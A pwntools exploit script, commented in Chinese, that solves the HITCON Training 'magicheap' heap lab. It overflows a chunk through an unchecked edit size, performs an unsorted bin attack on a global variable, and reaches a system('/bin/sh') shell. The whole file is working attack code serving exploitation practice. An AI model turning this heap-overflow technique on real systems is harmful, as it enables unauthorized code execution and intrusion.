from pwn import *

# magicheap (HITCON Training lab14) — libc 2.23
# 无 UAF、无 show，唯一漏洞 = edit 的 size 不校验 → 溢出
# 打法：unsorted bin attack 写全局 magic，过 magic>0x1305 后 l33t() 弹 shell（不用 leak 基址）

context.log_level = 'debug'
context.arch = 'amd64'
p = process(['./ld-2.23.so', '--library-path', '.', './magic'])  # 远程改 remote('host', port)

elf = ELF('./magic')
magic = 0x6020a0


def add(size, content):
    p.sendlineafter(b'Your choice :', b'1')
    p.sendlineafter(b'Size of Heap : ', str(size).encode())
    p.sendafter(b'Content of heap:', content)


def edit(idx, size, content):
    p.sendlineafter(b'Your choice :', b'2')
    p.sendlineafter(b'Index :', str(idx).encode())
    p.sendlineafter(b'Size of Heap : ', str(size).encode())
    p.sendafter(b'Content of heap : ', content)


def delete(idx):
    p.sendlineafter(b'Your choice :', b'3')
    p.sendlineafter(b'Index :', str(idx).encode())


# 三块：0x40 / 0x90 / 0x20（第三块隔离 top，防 free 并进 top）
add(0x30, b'a'*0x30)
add(0x80, b'b'*0x80)
add(0x10, b'c'*0x10)

# free 0x90 块 → unsorted bin（0x90 > 0x80 不进 fastbin）
delete(1)

# 溢出 chunk0，改 chunk1 的 bk = magic-0x10，保留 size = 0x91
edit(0, 0x50, b'a'*0x30 + p64(0) + p64(0x91) + p64(0) + p64(magic - 0x10))

# malloc 触发 unsorted unlink → magic = main_arena+0x58
add(0x80, b'x')

# 菜单输 4869(0x1305) → magic > 0x1305 → l33t() = system("/bin/sh")
p.sendlineafter(b'Your choice :', b'4869')

p.interactive()
